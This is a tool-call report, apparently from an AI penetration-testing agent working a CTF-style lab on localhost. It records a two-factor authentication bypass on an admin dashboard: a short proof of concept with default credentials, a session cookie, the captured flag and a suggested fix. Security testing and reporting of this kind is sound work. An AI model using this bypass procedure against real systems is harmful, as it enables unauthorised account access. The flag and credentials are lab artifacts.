# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: 3MsEjXqe21Go8BojiOt0R07dLLM
- **Identifier**: report_2fa_bypass_risk

## Parameters

### Parsed Parameters (YAML)

``````````yaml
detail: 'POST /login admin/adminpassword 后返回 session cookie（payload 仅 {"role":"admin"}，不含 2FA 通过标志）。直接携带该未完成 2FA 的 cookie 访问 GET /admin/dashboard 即返回 200 Admin Dashboard，无需经过 /admin/2fa 验证。dashboard 页面含 flag 属性泄露 flag{51ffd771-8825-4455-911a-3110d0d9c63b}。修复: 在 dashboard 等 admin 资源校验 session 中 2FA 已验证标志，2FA 未通过时强制重定向。'
poc: '1) POST /login form: username=admin&password=adminpassword&role=admin 得 Set-Cookie session=eyJyb2xlIjoiYWRtaW4ifQ.aw7Ifg.gq0MnphxfixDKHdDurjUbwyyB9Y；2) GET /admin/dashboard 带该 Cookie -> 200，body 含 flag{51ffd771-8825-4455-911a-3110d0d9c63b}'
runtime_id: d4b65da2-c572-412f-b2f0-26bb6fc48b60
summary: Admin 2FA 鉴权绕过：/admin/dashboard 仅校验 session role，不校验 2FA 完成状态
target: http://127.0.0.1:5003
title: Admin 2FA 绕过（dashboard 未校验 2FA 状态）
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "c21a329321cee4d97c80307bbb42e30f"
}

OBSERVATIONS:
[risk][INFO] Admin 2FA 绕过（dashboard 未校验 2FA 状态） | Type: info


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/25_cybersecurity-risk_report_2fa_bypass_risk/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/25_cybersecurity-risk_report_2fa_bypass_risk/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/25_cybersecurity-risk_report_2fa_bypass_risk/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/25_cybersecurity-risk_report_2fa_bypass_risk/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/25_cybersecurity-risk_report_2fa_bypass_risk/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/25_cybersecurity-risk_report_2fa_bypass_risk/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/86_session_20261201_d4b65/task_react-http1270015003a_simple_company-3MsDxYiG/tool_calls/25_cybersecurity-risk_report_2fa_bypass_risk/manifest.json)
